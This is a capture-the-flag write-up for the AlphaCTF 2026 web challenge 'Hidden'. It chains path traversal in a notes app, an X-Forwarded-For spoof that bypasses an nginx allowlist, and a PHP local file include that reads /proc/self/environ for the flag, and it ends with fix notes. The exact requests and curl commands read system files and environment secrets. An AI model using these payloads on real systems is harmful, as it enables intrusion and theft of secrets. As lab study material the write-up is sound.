# Hidden — AlphaCTF 2026

**Category:** Web  
**Points:** 500  
**Author:** fodhil  
**Flag:** `Alphactf{LFI_to_RFI_like_a_real_hacker!!!!!!!!!!}`

> The Notes App gives you a place to keep your thoughts. The site keeps a secret
> of its own.

"Hidden" was a web challenge with two layers. The public app is a tiny notes
service served as a raw TLS stream on port 9305. Behind it, nginx also proxies
an internal PHP application on `php.localhost`. The solve was:

1. path traversal in the notes reader → read the app source and the nginx config;
2. `Host: php.localhost` + a spoofed `X-Forwarded-For` → reach the hidden vhost;
3. LFI in the PHP app → `/proc/self/environ` → flag.

---

## 1. The Notes App

The instance was a single TLS endpoint:

```bash
ncat --ssl hidden-85606b6ca22e.challs.alphabit.club 9305
```

It spoke ordinary HTTP/1.1 over TLS. The home page had a create form, and after
creating a note the app redirected to `/note?note_id=<uuid>`.

A normal note looked like this:

```http
POST /create HTTP/1.1
Host: hidden-...:9305
Content-Type: application/x-www-form-urlencoded

content=hello world
```

The response redirected to `/note?note_id=d753724e-aa50-4814-b6db-f18c9cf890a0`,
which rendered the note content. No SSTI, no obvious client-side sink. The
interesting part was the `note_id` parameter.

---

## 2. Path traversal in `/note`

The app joined `note_id` directly onto its notes directory:

```http
GET /note?note_id=..%2f..%2fetc%2fpasswd HTTP/1.1
```

That returned the contents of `/etc/passwd` in the note viewer. We now had an
arbitrary file read as the web user. The first files worth reading were the
app itself and the nginx configuration:

```http
GET /note?note_id=/app/app.py
GET /note?note_id=/etc/nginx/nginx.conf
```

`/app/app.py` confirmed the join and showed the notes directory. The nginx
config was the real prize:

```nginx
server {
    listen 443 ssl;
    server_name _;

    location / {
        proxy_pass http://notes:8000;
    }
}

server {
    listen 443 ssl;
    server_name php.localhost;

    allow 127.0.0.1;
    allow 192.168.0.0/16;
    deny all;

    location / {
        proxy_pass http://php:80;
    }
}
```

There was a second vhost, `php.localhost`, restricted to loopback and the
internal Docker network.

---

## 3. Bypassing the allowlist

The `allow`/`deny` rules are evaluated against the client address. But nginx
was behind another proxy and the config used the default real-IP handling: it
trusted `X-Forwarded-For`. Spoofing the header made nginx believe the request
came from `127.0.0.1`:

```bash
curl -k https://hidden-85606b6ca22e.challs.alphabit.club:9305/ \
  -H 'Host: php.localhost' \
  -H 'X-Forwarded-For: 127.0.0.1'
```

The response was a small PHP site with a `?page=` parameter.

```html
<a href="/?page=home">Home</a>
<a href="/?page=about">About</a>
```

---

## 4. LFI to the flag

The PHP app included the `page` parameter without sanitising it:

```bash
curl -k 'https://hidden-85606b6ca22e.challs.alphabit.club:9305/?page=/etc/passwd' \
  -H 'Host: php.localhost' \
  -H 'X-Forwarded-For: 127.0.0.1'
```

`/etc/passwd` rendered, so the include was a plain local file include. The flag
was not in a file on disk — it was an environment variable. `/proc/self/environ`
is the process environment of the PHP worker, and it is readable through the
same include:

```bash
curl -k 'https://hidden-85606b6ca22e.challs.alphabit.club:9305/?page=/proc/self/environ' \
  -H 'Host: php.localhost' \
  -H 'X-Forwarded-For: 127.0.0.1' \
  | tr '\0' '\n' | grep -aoE 'Alphactf\{[^}]*\}'
```

```text
Alphactf{LFI_to_RFI_like_a_real_hacker!!!!!!!!!!}
```

---

## 5. What made it interesting

The notes app alone was a straightforward path traversal. The challenge was
the pivot: the traversal let us read the nginx config, the config revealed a
hidden vhost, and the vhost's allowlist was bypassable because it trusted a
header. Then the PHP app turned a file read into an environment leak.

Small mistakes stacked into a full chain:

- joining user input onto a filesystem path;
- trusting `X-Forwarded-For` in an access rule;
- including a user-controlled path in PHP;
- putting the flag in the process environment.

## 6. Fix notes

- Canonicalise `note_id` and serve notes by database ID, not by path.
- Do not use `X-Forwarded-For` for authorisation unless the proxy is trusted and
  the header is stripped at the edge.
- Replace `include $_GET['page']` with a fixed allowlist of templates.
- Keep secrets out of the process environment; use a secret manager or a file
  readable only by the app user.
